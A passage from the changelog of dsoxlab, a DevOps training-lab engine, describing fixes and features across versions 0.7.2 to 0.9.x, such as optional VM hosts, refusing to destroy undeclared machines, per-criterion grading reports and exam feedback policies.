  false sentences in versioned Markdown outside `labs/` and `solution/`,
  CHANGELOGs excluded: `list-labs` to run before `validate-structure` (false
  since 0.1.97), `dsoxlab status` as the host reachability test (it is
  `dsoxlab infra status`), `runtime.host` (never read), fixtures copied flat
  (false since 0.1.37). Measured on the catalogues on 2026-11-14: 38 files in
  18 catalogues, no false positive. `validate-structure --json` gains the
  `stale_doc` count, an additive key.

### Documentation

- **Durable decisions now live in `docs/decisions/`, one record each** (#203).
  Several modules carried architecture reasoning in their comments: why a
  `flock` and why its file is never deleted, why `ansible-core` is declared
  despite its 100 MB, why first-boot packages do not block. That reasoning was
  in the right words but in the wrong place: it made files long, and could not
  be found when asking "why this choice?". Fourteen records, each in English
  and French, with the same short shape: context, decision, consequences, what
  would reverse it, status and date. The eight decisions listed in the issue
  are joined by six taken since: the fixture reversal, the `degraded` state of
  a lab without its engine, the three outcomes of a check, the stable index of
  optional hosts, the refusal of out-of-contract hosts, and the catalogue table
  measured on the published repositories. The reasoning was moved, not
  summarized: every measurement keeps its date.
- **The code keeps one line and a pointer.** `locking.py`, `pyproject.toml`,
  the two template READMEs, `test_journal_en_anglais.py`, `infra/terraform.py`,
  `scripts/gen-catalogues.py` and a few docstrings now say the essential in one
  line and point at their record. Comments that explain a single line stay
  where they are. No behaviour changes.
- **`tests/test_decisions.py` keeps the directory honest**: each record has its
  sections and its twin in the other language, the index lists every record,
  and every `docs/decisions/…` pointer written in the repository leads to an
  existing file. It is shown to refuse a broken pointer.
- `docs/README.md` and `docs/design-principles.md` (and their French versions)
  point at the new directory: the principles say what is true, the decisions
  say why it was chosen.

## [0.9.2] - 2026-11-14

### Fixed

- **`dsoxlab catalog list` offers every public catalogue, and the README counts
  their labs instead of reciting a hand-written figure.** The README announced
  414 labs across 12 catalogues, 64 of them for Kubernetes; the published
  repositories carried 699 labs across 18 catalogues, 111 for Kubernetes. Seven
  public catalogues were missing from the packaged manifest, so `catalog list`
  never offered them: publier-service, proxmox, gitlab-ci, bdd, certificats,
  artefacts and mlops. The figures were typed into `templates/catalogues.yml`,
  and the only check compared them with the local disk, and only when the
  manifest itself changed.
- **The manifest no longer carries any figure.** `scripts/gen-catalogues.py`
  counts `labs/**/lab.yaml` on the default branch of each PUBLISHED repository
  through the GitHub API, the one a learner clones, and rewrites the README
  table. It refuses a private or archived repository listed in the manifest,
  and names any public repository of the same owners that carries labs without
  being listed. Without network, or on a truncated tree, it exits 2 instead of
  concluding. A catalogue that publishes no lab yet (certificats, measured
  today) stays in the manifest and out of the table.
- **The pre-push hook runs it on every push**, not only when the manifest
  changes, since the catalogues are what moves; CI runs the same hook with the
  job token, which only lifts the anonymous rate limit.

## [0.9.1] - 2026-11-14

Open bugs settled, the most serious one being a silent loss of VMs.

### Fixed

- **`provision` no longer destroys machines that this `meta.yml` does not
  declare** (#357). Two checkouts of one repository (two clones, two git
  worktrees) share one Terraform state, named by `repo.id`. The one declaring
  fewer hosts used to destroy the others' machines on its first `provision`,
  without a word. `provision` (with or without `--host`) and
  `destroy --optional-hosts` now name every machine of the state that is
  neither a common nor an optional host of this `meta.yml`, and refuse with
  the new exit code **12** (`HOTES_HORS_CONTRAT`). `provision --prune` destroys
  them on purpose, naming them. `destroy` names them before asking, even with
  `--yes`.

  Refusing was chosen over the two other options. Keeping them silently in
  `var.hosts` is impossible: this `meta.yml` does not know their size or
  distribution. Destroying them after a warning still loses a VM that another
  session may be using in the middle of a lab. A refusal costs one command;
  a lost VM costs the other person's work. The refusal holds even with
  `--host`, which would not destroy them: the next `provision` without
  `--host` would, so it is better said at first contact.

- **`run`, `reset` and `clean` name the gesture when no provider is resolved**
  (#319). On a `vm` lab whose `infra.provider` is a list, with none active,
  they printed a full Python traceback (`ProviderUnresolved`). They now print
  the same message as `provision`, with `dsoxlab use --provider …`, and exit
  with code 1, before any lock or playbook.

- **`validate-structure` names each defect** (#335). The `doc_url` checked by
  `--check-urls` were never printed: their heading was missing from the
  display table, so the command exited 1 on its conclusion alone. Each defect
  now has its own line (lab, file, field, message, and the URL when the message
  does not carry it), printed without wrapping so CI logs do not cut the URL.
  The conclusion gives the count: "2 lab(s) out of 63 have…". `--json` is
  unchanged.

- **`list-labs`: help without domain names, `--all`, and an empty result that
  explains itself** (#308). The help of `--section`, `--level` and `--bloc`
  quoted values from one catalogue ("linux, ansible…", "l1, lfcs…", "1-8"); it
  now says where the value comes from. `--all` / `-a` ignores the active
  context for one listing, without changing it. An empty result caused by the
  context adding up with the filters says so, with the number of labs that
  match without the context.

- **Incus: a host without `role` no longer fails every `provision`.** The
  template set `user.lab.role` even when empty; Incus drops an empty config
  key, so the provider failed on "Provider produced inconsistent result after
  apply: element "user.lab.role" has vanished" and left the instance tainted,
  recreated on every following `provision`. The key is now set only when the
  role has a value. `role` is optional in the contract, so any catalogue, and
  any optional host of 0.9.0, declared without it was affected on Incus; none
  of the catalogues measured on 2026-11-14 had such a host. Found by the first
  real Incus run of the optional hosts.

- **The author documentation says what the engine does.** Four gaps found
  while writing the author part of the DSOXLab course: `new catalog` was said to
  write no `conftest.py` and, in its help, four items, when it lays a complete
  foundation (conftest, CI and release workflows, pre-commit, governance, its
  own tests); the generated `CONTRIBUTING` still said to run `list-labs` before
  `validate-structure`, advice obsolete since 0.1.97; `learning.sync`, read by
  `login` and `push`, was documented only in the JSON schema, and the contract
  still claimed dsoxlab "never" sends anything; the author guide did not say
  that the generated `conftest.py` deliberately imports nothing from dsoxlab,
  so a `vm` catalogue adds `build_inventory` itself. A test now holds each one.

### Changed

- **`services/doctor.py` is split into a package of check families** (#199):
  `services/doctor_controles/` holds the model, tooling, KVM, libvirt pools,
  Incus, resources, network, catalogue and containers checks, none above 271
  lines. `services/doctor.py` (1710 lines before, 396 now) stays the entry
  point: it re-exports every name and keeps the required/informative ranking
  and `collect_checks`. No behaviour change: same outputs, same exit codes
  (9, 10), and the existing test suite passes without a single test modified.

### Not changed

- **#358** (`start` and `doctor` counting the whole catalogue) was already
  fixed in 0.8.2; nothing remained in the code. Two tests now cover its
  interplay with the optional hosts of 0.9.0: `start` of a lab that names an
  optional host through a role passes it to the provisioning, and `reset`
  never removes an optional host. The point "measure what `destroy --host`
  does to a shared base image" needs a real infrastructure and stays open.

### Measured

- **Optional hosts on Incus 7.2**, 2026-11-14, with this branch and a trial
  catalogue of one common host and two optional ones, all without `role`:
  `provision` started only the common host (`.11`); `run` of a lab naming the
  second optional host started it at `.13` (index 2) and played the foundation
  on it; a second `provision` exited 0 with a Terraform plan showing no change
  and the same instance uuids; `clean` kept the optional host;
  `destroy --optional-hosts` removed it alone, the common host keeping its
  creation time, its foundation and the SSH fragment. Before the Incus fix of
  this release, the same run failed at the first `provision`.
- **A catalogue provisioned before 0.9.0 moves no address**: on the Kubernetes
  catalogue, three KVM machines running, a `terraform plan` on a copy of its
  state, with the 0.9.0 templates and the variables 0.9.0 generates, showed no
  change (indexes 0, 1, 2 equal to the former ranks). The 0.9.0 pull request
  had left this point covered by unit tests only.

## [0.9.0] - 2026-11-14

Hosts that only a few labs need, without making every learner run them.

### Added

- **`infra.optional_hosts` in `meta.yml`** (#365). Same fields as
  `infra.hosts`, declared once. A lab uses one by naming it, as it names any
  host, in `runtime.targets[].host` or `roles`; nothing new goes in
  `lab.yaml`. The need behind it: two high-availability labs of the Kubernetes
  catalogue want two more control planes and a load balancer, about 5.6 GB.
  Added to `hosts`, they would have pushed every learner of that catalogue past
  16 GB for the sake of two labs.

  | Moment | What happens to an optional host |
  | --- | --- |
  | `provision` without `--host` | not started; one already running is kept |
  | `run` or `start` of a lab that names it | started if it does not answer, then the catalogue's foundation is played on it |
  | `clean`, `reset` | kept: rebuilding several machines on every try costs minutes |
  | `destroy --optional-hosts` | removed, and only it |
  | `destroy` | removed with everything else |
  | `doctor` alone | not counted in the catalogue's memory |

- **`dsoxlab destroy --optional-hosts`** removes the optional hosts labs have
  started, and nothing else: the common hosts, their foundation and the SSH
  fragment that reaches them stay. It cannot be combined with `--host`.

- **`validate-structure` refuses a host name declared twice**
  (`hote_en_double`) across `infra.hosts` and `infra.optional_hosts`: both feed
  the same Terraform `for_each`, and a duplicate used to fail the first
  `provision` on a message that did not name the `meta.yml`.

### Changed

- **A host's address derives from an explicit index, not from its rank in
  `var.hosts`.** The three packaged templates (kvm, incus, outscale) read
  `hosts[].index`, the host's position in the full list of the `meta.yml`,
  common hosts first. Without it, starting one optional host without its
  neighbour would shift an address from one provision to the next, and the
  libvirt provider fails on any in-place update of a running domain. For a
  catalogue without optional hosts, the index equals the former rank: no
  address moves.

- **The catalogue's foundation is replayed for a host that never received it**,
  even when the playbook is unchanged. The marker now remembers which hosts
  received it, and a `provision --host` adds to that list instead of replacing
  it. A host removed by `destroy --optional-hosts` leaves the list, so that it
  receives the foundation again when it comes back.

- **`destroy --host` resolves its hosts like `provision --host`**, through the
  same function: same messages, same exit codes.

### Measured

On a real libvirt 10 hypervisor, with a trial catalogue of one common host and
two optional ones, on 2026-11-14: `provision` started only the common host;
`run` of a lab naming the second optional host started it at `.13` (its
position), not `.12` (its rank among running hosts), and played the foundation
on it before `setup.yaml`; a second `provision` left a Terraform plan with no
change and both libvirt domain ids untouched; `clean` kept the optional host;
`destroy --optional-hosts` removed it alone, left the common host running with
the same domain id and its foundation, rewrote the SSH fragment, and the next
Terraform plan showed no change.

## [0.8.3] - 2026-11-10

One defect in the release check, and a correction to 0.8.2.

### Fixed

- **`scripts/check-release.py` no longer reports "CI green" on zero runs**
  (#359). An empty JSON list is written `"[]"`, hence non-empty: none of the
  "unknown state" branches opened, and the script fell into the green `else`.
  Measured just before the `v0.8.2` tag: run from an unmerged branch, where CI
  never runs, it reported "CI green on this commit" on a commit nothing had
  built. That is the very fault this repository refuses elsewhere: `doctor` has
  an exit code of its own, `10`, for "could not be measured". Here the verdict
  decides a tag, and a version published on PyPI cannot be taken back.

  The message names the cause and the move: CI runs only on `main` and on pull
  requests, so merge first. It also recalls that `gh run list --commit <sha>`
  needs the **full** SHA: given a short one it returns `[]` without an error.

- **The count announced in the 0.8.2 entry was wrong, and is corrected in this
  entry** (#359). It claimed "61 of its 66 labs target a single host" and "the
  five that need the worker all declare it through `roles`". Counted target by
  target, it is **59** labs on one host and **7** on two, and those seven did
  **not** declare the worker. The count treated alternative `targets`, which a
  learner picks with `--target`, as simultaneously required hosts; only `roles`
  declares a cumulative need.

  Those seven labs failed under 0.8.2 on
  `ssh: connect to host 10.10.50.12: No route to host`, measured on real VMs:
  up to 0.8.1, `provision` brought up the whole catalogue and the missing
  declaration stayed invisible. Their `lab.yaml` files are fixed in the
  catalogue, with a guard that refuses a lab naming a host it does not declare.

  The `v0.8.2` tag is not moved: its entry keeps the wrong count as it was
  published, with the dated correction below it. This version is the one whose
  changelog is right at its tag.

## [0.8.2] - 2026-11-10

One defect, and it made a whole catalogue unplayable on a machine that could
nonetheless play every one of its labs.

### Fixed

- **`start <lab>` now brings up and counts only the hosts of THAT lab**
  (issue #358). Three paths reasoned about the whole catalogue, never about the
  lab being played:

  - `doctor` summed the `ram_mb` of **every** host in `meta.yml`, and that
    check is **required** as soon as a host is declared;
  - `start` read `rapport.failing()` and exited with **code 2**;
  - `_infra_prete` returned false as soon as one catalogue host had no address,
    **without even probing**, and `start` then rebuilt the whole plan through a
    `provision` with no `--host`.

  Measured on `kubernetes-dsoxlab-training`, which declares three hosts and
  10752 MB: **59 of its 66 labs target a single host**, and none asks for more
  than 6656 MB. Adding two labs on a third host therefore made all **66** labs
  unplayable on an 8 GB machine, when before that addition the other 64 ran
  there.

  > **Corrected on 2026-11-10, after measuring on real VMs.** This entry first
  > claimed "61 of its 66 labs" and stated that "the five that need the worker
  > all declare it through `roles`". Both were wrong, and the second said the
  > opposite of the truth. The count treated **alternative** `targets`, the
  > ones a learner picks with `--target`, as simultaneously required hosts,
  > whereas only `roles` declares a cumulative need. Counted target by target:
  > **59** labs on one host, **7** on two.
  >
  > And those seven did **not** declare the worker they use. Up to 0.8.1,
  > `provision` brought up the whole catalogue and that missing declaration
  > stayed invisible; 0.8.2 exposed it by making them fail on
  > `ssh: connect to host 10.10.50.12: No route to host`. The catalogue's seven
  > `lab.yaml` files have been fixed, and a guard there now refuses a lab that
  > names a host without declaring it. The `v0.8.2` tag was not moved: only
  > this entry is corrected.

  The precedent that governs the chosen shape: the **disk** portion of the same
  check had already been reduced to "inform without concluding" (issue #209),
  because comparing a theoretical maximum against a measurement painted red
  installations that provision perfectly well. A `doctor` run on its own
  therefore keeps the catalogue total, which is the useful figure outside a
  lab; it is `start <lab>` that restricts, because it alone knows what its lab
  needs.

- **The memory of already-running hosts is no longer counted twice**
  (issue #358). The check compares the **current** `MemAvailable` against the
  demand, and that supply has already dropped by whatever the running machines
  consume. A second `start` asked for their memory again, and so exited with
  code 2 on an infrastructure that was **already up**, on a tightly sized
  machine. The demand now covers only the lab's hosts that do not answer yet.

### Changed

- **`_hotes_a_monter` replaces `_infra_prete` as the primitive**, and it
  **names** the hosts instead of returning a boolean. Two questions depend on
  it and must get the same answer: what to provision, and what memory to ask
  for. `_infra_prete` remains, as a boolean reading of it.

- **`resoudre_target` moves out of `VmRuntime`** and becomes a function of the
  `runtimes.vm` module. `start` must know which hosts to bring up without
  instantiating a runtime; if each redid the resolution priority they would
  silently diverge, and `start` would bring up a machine `run` does not use.

- **`Target.hosts()` answers "which machines does this lab need?"**: the
  primary host and those of its `roles`, deduplicated and in a stable order.
  Roles count as much as the primary host, and ignoring them underestimated a
  multi-host lab's needs.

- **`None` and `[]` are no longer conflated** in the restriction. `None` means
  "no restriction", hence the whole catalogue; `[]` means "this lab asks for no
  host", hence a null demand. A `shell` lab falls in that second case, and the
  first version of this fix had it claim the catalogue's 10752 MB for VMs it
  never brings up. FQDNs of which none belong to the catalogue do fall back to
  the whole catalogue: announcing "0 MB required" would be green on any machine.

## [0.8.1] - 2026-11-09

Seven issues found on 0.8.0: six defects, and one feature.

Five of the six defects are the same mistake: two paths of the engine said two
different things about the same fact, and each of them, measured alone, returned
exactly what was expected of it. The feature answers a question no command could
handle: where does this machine come from?

### Added

- **`dsoxlab infra origin` says where a provisioned machine comes from**: which
  catalog, and the directory it was provisioned from (issue #345). The question
  came up in front of a `virsh list --all` with no command to answer it: the
  state directory gives the `repo.id` but never the path of the clone, and
  `catalogue-actif` is a mutable pointer, so a proof of origin that is not one.
  Read-only, and catalog-free: the command answers from anywhere, `/` included,
  which is its whole point. `--all` lists what is recorded on this machine,
  `--provider` settles two same-named resources, and `--json` returns the same
  document for an automated caller.
- **Provenance is written in two places, deliberately.** A local index per
  catalog (`~/.local/state/dsoxlab/<catalog-id>/provenance.json`, schema
  `dsoxlab-provenance-v1`, atomic write — one file per repository because
  dsoxlab's write lock is per repository too), **and** the resource's own
  metadata: a `<metadata>` block under a dsoxlab namespace on libvirt,
  configuration keys in the `user` space on Incus. The second is the one that
  still answers once local state is gone, and the only one of the two that
  travels with the machine. Measured: with the index deleted,
  `dsoxlab infra origin` still answers, and says it read the resource.
- **The recorded path is the one AT provisioning time, and is never rewritten.**
  That is what makes it a proof rather than a pointer. A moved or deleted clone
  therefore does not correct the origin: the command shows the path as recorded,
  followed by its state (present, or gone), and names in the conditional a
  catalog with the same `repo.id` found elsewhere. A machine added to an already
  provisioned `meta.yml` gets its own date, not that of the first ones.
- `destroy` removes from the index what it **actually** destroyed. That code is
  only reached after the orphan check, which exits 6 if any are left: a machine
  still standing keeps its trace, and it is exactly the one whose origin will be
  looked up.

#### What the providers allow, measured before writing a line of template

Terraform 1.16.1, on 2026-11-09, because the issue asked for it and because the
libvirt provider has already failed on an XML read-back (issue #234):

- `dmacvicar/libvirt` **0.9.7** accepts raw XML in `libvirt_domain.metadata` and
  writes it into `<metadata>`. Read back **without Terraform** by
  `virsh metadata <domain> <namespace>`, and a second plan reports no change.
- `lxc/incus` **0.5.1** against an Incus **7.2** server accepts `user.*` keys,
  read back by `incus config get` or `incus query`, which also returns the
  project. The plan stays stable although `config` is both `optional` and
  `computed`.
- **The trap, found by a real provision and not by the bench**: the libvirt
  provider fails on **any** in-place update of a running domain, its `.id` going
  from 21 to 22 between the write and the read-back ("Provider produced
  inconsistent result after apply"). A bench on a stopped domain does not see
  it. Design consequence: provenance must be **stable** across applies, so the
  resource is read before being written. Without that, deleting the index was
  enough to make the repository impossible to provision.

### Fixed

- **`submit` now exits 1 when the submission is not accepted** (issue #349). On
  a refused exam it displayed the refusal, then exited **0**, where `check`
  exited 1 on the very same lab: a CI chaining `submit` could only detect the
  refusal by parsing translated prose. Three cases mean 1, and that is exactly
  `check`'s contract: a refused exam, failing tests on an ordinary lab, and a
  run that could measure nothing, which does not even record an attempt.
  Documented in `docs/exit-codes.md`.
- **A not-evaluated criterion carries its mention on a guided lab too** (issue
  #350). Under the `full` policy, a criterion the machine could not check
  (failing fixture, collection error) was listed among the failed tests, under a
  red cross and without a word: the learner could not tell "your work is wrong"
  from "the check could not happen", although the two expected reactions are
  opposite. It is now shown with its `?` and its mention, after the failures and
  under the same heading, as `first-line` and `verdict` already did. The tests of
  a declared criterion are removed from the failure list, so that one blocked
  check is not stated twice in two different ways.
- **`reset` stops then recreates the lab's services** (issue #351). It describes
  itself as "clean + start", yet left the containers declared by
  `runtime.services` alone, which `clean` stops: on a lab with services, a
  learner resetting everything restarted from a database they had populated on
  the previous round, and their "fresh" lab did not look like a first `run`. The
  stop and the recreation happen before the setup, so that a `setup.yaml` never
  talks to a missing service. The full lifecycle is described in
  `docs/contract-v1.md`.
- **A `vm` lab without `setup.yaml` or `cleanup.yaml` states its sentence, and
  nothing around it** (issue #352). `runtimes/vm.py` raised a
  `FileNotFoundError` whose message was already complete; with no `filename`,
  the generic net in `_socle` could only wrap it into "File not found: « … »",
  and the learner read one message inside another. It is a `RuntimeError` now,
  which `run`, `clean` and `reset` all three catch: the contract sentence,
  prefixed with `✘`, and exit code 2.
- **Em dashes in labels built by the code are gone** (issue #353, following
  #333). #333 had cleaned the strings in `fr.py`; some remained in labels
  composed **outside** the translation tables, which show up in both languages:
  the title of the `status` panel, the `challenge` rule, the `show` card, a
  course section heading, the host and URL diagnostic lines, and the summary of a
  failed ansible task. `en.py` had never been treated, and `fr.py` still held
  four "space comma" sequences left by the previous replacement. The punctuation
  of the two titles that mix a translated label with an identifier now belongs to
  the translation rather than to the code, so it can no longer produce an English
  `Lab state : lab`.
- **`destroy` asks for `--yes` instead of answering "Aborted."** (issue #354).
  Run without a terminal and without `--yes`, it displayed its question, then
  two words with no subject and no next move, and exited 1. Both of its
  questions now go through the helpers `clean` and `reset` already use: the
  destruction prompt names the cause and `--yes` and exits 2, and the removal of
  the machines left on the hypervisor, whose "no" is a normal outcome, says why
  nobody could answer and exits 6 with the command that removes them. A guessed
  "yes" there would undefine same-named domains that nothing guarantees belong to
  this catalog.

### Changed

- The help of `-v` states that it is a **global** option, placed before the
  command: `dsoxlab check <lab> -v` answers "No such option: -v" with exit code
  2 (issue #355).

### Documentation

- `docs/learner.md` and its French version describe what `check` shows depending
  on the type of lab (`full`, `first-line`, `verdict`), the fact that an exam
  gives nothing more even with `-v` or `--json`, the "not evaluated" state of a
  criterion, the "nothing was measured, nothing is recorded" case, and where `-v`
  goes (issue #355).
- `docs/machine-output.md` and its French version state that `observation`
  carries only the **first line** of the author's message, capped at 280
  characters, **on a `full` lab too**: the screen and the export do not say the
  same thing, and that is deliberate.

### Tests

- `tests/test_lot_0_8_1.py` defends the four behavioural inconsistencies, with a
  counter-example per family. Every one of these tests fails against the 0.8.0
  code, which was verified before keeping them.
- `tests/test_ponctuation_des_libelles.py` rejects any long dash in a string
  literal **used as a value** in `src/dsoxlab/`, through the syntax tree rather
  than `grep`: a docstring reaches no screen, and a check that flagged them would
  be red permanently. A witness verifies that the measurement can refuse.
- Two stubs in neighbouring tests pointed at `cli._validation._run_check`, which
  `submit` does not call: the patch was inert and those tests passed on "nothing
  was collected", never on the 40/100 they announced. The comment next to them
  already named the trap, and pointed at the wrong target.

## [0.8.0] - 2026-11-09

### Added

- **The engine now produces an internal structured report of each `check`
  run, with no visible change** (lot A of issue #336). A pytest plugin shipped
  inside the wheel (`dsoxlab/rapport_pytest/dsoxlab_rapport.py`, standard
  library and pytest only, no import of `dsoxlab`) is loaded with
  `-p dsoxlab_rapport` from a directory placed first on the subprocess
  `PYTHONPATH`, which covers all four ways `resolve_pytest_cmd` can launch
  pytest. It writes one JSONL line per test phase into a temporary directory
  that `check` removes afterwards. Both execution paths of `check_lab`
  (captured and streamed) pass it and read the report back into a new
  `CheckResult.criteres`.
- **One result per criterion**, `ResultatDeCritere`: an identifier (the pytest
  nodeid without its file path, sanitised to letters, digits and `_ . : [ ] -`,
  at most 128 characters; two failing parametrized cases give two criteria; two
  same-named tests in two files get their sanitised path back so they stay
  distinct), the full nodeid, the phase, a state (`satisfied`, `unsatisfied`,
  `not_evaluated`), where the message comes from, and the author's message when
  there is one. A fixture error or a collection error is `not_evaluated`, never
  `unsatisfied`; a teardown failure after a passing test stays `satisfied` with
  a `teardown_error` mention. The author's message is the one written in the
  `assert` or in `pytest.fail`, cut before pytest's own explanation; the text of
  a technical exception is never kept, so it can never reach a learner by
  accident.
- `CheckResult.criteres` is `None` when the report is absent, truncated or
  unreadable: unknown is not "zero criteria", and `check` then keeps the text
  path it always had. If a launcher hides the plugin from pytest, the run is
  replayed without it rather than turning a measurement into a failure.
- **Each recorded attempt now keeps what is needed to read it again later**
  (lot B of issue #336): `attempt_id` (uuid4), `lab_digest` (16 hexadecimal
  characters of a SHA-256 over `lab.yaml`, `challenge/tests/**` and
  `challenge/hints.yaml`, independent of git, caches excluded),
  `catalog_revision` (the revision at the time of the check, no longer only at
  export time), `criteria` (one result per criterion, with the author's message
  and never a technical text) and `hints_seen` (the hints taken, with their `id`
  read in `hints.yaml`, copied onto the row because `reset` erases the requests).
  Five nullable columns added by the existing additive migration; a 0.7.3
  database is read as before and its rows give `NULL`, meaning unknown.
- **The export carries them, by compatible extension of `dsoxlab-evidence-v1`**
  (lot C): `attempt_id`, `lab_digest`, `catalog_revision`, `not_evaluated`,
  `hints_seen` and `criteria` on each line, all `null` on a line written before
  0.8.0. The schema name does not change, no existing field changes meaning and
  `catalog.version` keeps its meaning. Every value is revalidated when read
  (identifiers restricted to letters, digits and `_ . : [ ] -`, 128 characters
  at most; observations 280 characters at most; no test id, path or technical
  text). `scores --json` is unchanged (`push` is covered below).
- **`lab.yaml` accepts `criteria:` and `feedback:`** (lot D of issue #336).
  `criteria` is an optional list of `{id, tests, label}`: tests grouped under a
  declared `id` become one criterion, satisfied only if all of them are (labels
  in `lab.yaml` for English and in `lab.<lang>.yaml`, matched by `id`).
  Without it, one criterion per test, as before. `feedback` is `full`,
  `first-line` or `verdict` and sets what `check` shows of a failed criterion:
  default `full` for a `lab` (output **strictly unchanged**), `first-line` for a
  `challenge`, `verdict` for a `capstone` or any lab with `exam_passing_score`.
  With `first-line`, `check` shows the criterion label, its verdict and only the
  first line of the author's message, so that the repair gesture written on the
  next lines is not handed out; with `verdict`, no message. A criterion that
  could not be evaluated is shown as *not evaluated: check impossible*, never
  as unsatisfied. The exported `observation` follows the same policy (first line
  at most 280 characters, `null` for `verdict`). `validate-structure` refuses an
  invalid or duplicated id, a criterion without a test, a test name that matches
  no function, a test claimed by two criteria and an unknown `feedback`.
  Contract, JSON schema and docs updated. **Behaviour change**: a `challenge`
  without `feedback:` now shows the first line only; set `feedback: full` to
  keep the old display.
- **A skipped test is no longer "not evaluated".** In `criteria`, `skip` and
  `xfail` give the state `skipped`; `not_evaluated` is restricted to blocked
  checks (fixture error, collection error), so that the site can present it as
  "check blocked by the environment". `not_evaluated` in the export is then a
  subset of `failed_checks` (a collection error, which has no test name, keeps
  its identifier).
- **`push` carries the attempt too** (lot E): `attempt_id`, `lab_digest`,
  `not_evaluated` (20 names at most), `hints_seen` (20 at most) and `criteria`
  reduced to `{id, state}` (40 at most; beyond that `null`, never a truncated
  list). Reading is tolerant and adds no new reason for discarding a line: a
  malformed field becomes `null`. `merge` keeps the triplet catalog, lab, date as
  its key; a line carrying an `attempt_id` replaces the same attempt held
  without one, never the reverse, and two lines with the same `attempt_id` but
  different dates stay two. The portal reads this store as an opaque value
  and does not refuse a section for new keys in the lines; the browser, which
  re-reads the store through a whitelist, rewrites it without the new fields until
  the site is updated, and the next `push` restores them: a temporary loss of
  detail on the browser side, never an emptied store. Size limits: see below.
- **`push` lightens what it sends before refusing for size.** The portal limits
  the proofs to 1,500,000 raw and 350,000 compressed bytes (measured on the
  payload, where the store is an escaped string). With the 0.8.0 detail a typical
  line weighs about 1,560 bytes instead of 630, so about 960 attempts fit instead
  of 2,380. Oldest attempts first, `criteria` then `hints_seen` then
  `not_evaluated` becomes `null`, only as much as needed: never a truncated list,
  never a removed line, never a v1 field, never the local database. `push` says
  how many old attempts were sent without their detail. When merging, the
  richest line wins for the same `attempt_id` (a lightened line never overwrites a
  detail the account holds), so a second `push` writes nothing. Beyond about
  2,380 attempts, even fully lightened, `push` still refuses and names the limit.
- **An exam gives nothing, not even with `-v`.** On a lab in `verdict` (a
  `capstone`, or any lab with an `exam_passing_score`), `dsoxlab -v check` no
  longer shows the raw pytest output: only the verdict per criterion and a line
  saying the detail is not available. In `check --json`, `output` is empty and
  the new `output_withheld` is `true`; `check --json` now also carries
  `failed_checks` and `criteria` (no observation in `verdict`). Only an explicit
  `feedback: full` or `first-line` opens an exam. `-v` and `output` are unchanged
  on `full` and `first-line` labs.
- **`criteria[].lessons`** (optional, one to five lesson URLs in the format of
  `doc_url`, `lab.yaml` only): where the site sends the learner to review a
  criterion once a result is sent. `validate-structure` checks the form,
  duplicates, an empty list and more than five, with no network request. The
  engine never shows nor exports them.
- **`transfer_of`** (optional, `lab.yaml` only; issue blog-roadmap #145, engine
  side): the id of another lab of the same catalog of which this lab is a
  transfer variant (same capability, with the context, a constraint or the
  diagnosis changed). A variant is an ordinary lab (`lab`, `challenge`,
  `capstone`): no new `lab_type`, no free-text note. `validate-structure`
  refuses an invalid identifier, a target absent from the catalog, a lab that
  targets itself, a target that is itself a variant (a family is one original
  lab and its variants, never a chain) and a `validation` lab on either side
  (`content_transfer_*`, EN and FR messages, listed in the author guide).
  `show --json` and `list-labs --json` expose `transfer_of` (`null` when
  absent), and `show` prints "Transfer variant of: <id>". The JSON schema, the
  known keys and the contract documents carry the field.

### Unchanged

- A variant keeps its own id and its own results: the database, the export, the
  push and the score are unchanged, and the relation never turns a guided lab
  into proof. A catalog without `transfer_of` produces the same output as
  before, apart from the new `transfer_of: null` field in the lab object.

- The score, `failed_checks`, `blocking_failed`, what `check` prints,
  `scores --json` and every exit code. The only thing that reads the new
  report is what is recorded and exported, as described above.

## [0.7.3] - 2026-11-03

### Fixed

- **A refused test is now said once, and no green tick closes it.** 0.7.0 added
  a line naming the blocking check; 0.7.1 added a second one to fix a wrong
  reason, without removing the first. Measured on the lab VM with 0.7.2, a
  refusal printed the refusal **twice**, in two wordings, "fix it, then submit
  again" **three** times counting the score line, and closed on
  `✔ Attempt saved. Continue with dsoxlab run <lab>…` in green, which a
  beginner reads as a pass. Both versions were measured on their own function,
  and never on what the learner sees. The two lines are merged into one that
  carries the percentage, the pass mark, the fact that it is cleared, and the
  names of the blocking checks; the closing line no longer wears the colour of
  success and names what is left to do; and the score line falls silent on a
  refusal, where it said "re-submit **if needed**" — needed is exactly what it
  is.
- **The relation between the score and the pass mark is computed, not assumed.**
  This trap has now bitten three times, always the same way: a message that
  **states** a comparison instead of making it. 0.7.0 wrote "80% of the scale,
  **below** the 75% pass mark" in front of a mark that was cleared; 0.7.1 fixed
  it by freezing the other direction; and the first writing of this very version
  therefore printed, measured on the lab VM, "you scored **20%** of the scale,
  which **clears** the 75% pass mark". A refusal on a blocking check happens both
  above and below the mark, so the message now picks its wording from
  `pct >= threshold`, and the below case says that **two** things are missing —
  without which a learner fixes the requirement and stays refused on the total.

- **The name read from pytest's output is the test function's, not its class'.**
  The nodeid was read with `::(\w+)`, which takes the **first** segment: a test
  inside a class yielded the class name. Silent consequence, and the worse of
  the two: an `exam_blocking_checks` naming such a test would never have
  matched, and the critical requirement would have been **disarmed without a
  word** — exactly the defect that field exists to close. Measured against real
  pytest output for the three forms of test.
- **An assertion message is no longer lost on a parametrized or class-based
  test.** The `FAILURES` section header takes three shapes
  (`Class.test`, `test`, `test[case]`), and the pattern recognised only the
  middle one: the other two matched nothing, so their message was dropped. This
  was not theoretical — three catalogue labs use `parametrize`, and the lost
  message is the bilingual sentence the lab author wrote for the learner. A
  parametrized test now yields the message of the **first** failing case.
- **`clean` and `reset` outside a terminal say why, instead of `Aborted`.**
  `typer.confirm(abort=True)` answered two words with no subject and no next
  move, and nothing named `--yes`, which is the answer. A CI run or a
  `dsoxlab clean < /dev/null` read a refusal whose cause was nowhere. The
  message now names the reason and the option, and the exit code is 2.

### Removed

- The `exam_blocking_failed` key, in both languages: its content is merged into
  the single refusal message. A test keeps it from coming back.

## [0.7.2] - 2026-11-02

### Added

- **The proof pushed to the account now says an exam was refused, and why.**
  `push` carried `failed_checks` but neither `blocking_failed` nor the
  verdict: a learner going through their account never saw that an exam was
  refused on its critical requirement, although `submit` and the export both
  knew. That was half a link.

  Two fields, and they are not of the same nature. `blocking_failed` is a
  **measurement**, like `failed_checks`, under the same bounds and the same
  cleaning. `exam_passed` is a **computed verdict**, and the first judgement
  this proof carries: every other field is a raw fact. It is therefore
  computed once, engine side, by `exam_verdict`, and the portal reads it
  without recomputing. Two computations would eventually diverge, and the
  learner would see two verdicts for one attempt.

  **"Unknown" is not "nothing".** An attempt recorded before 0.7.0 has
  neither: the columns did not exist. Its fields go out as `null`, never as
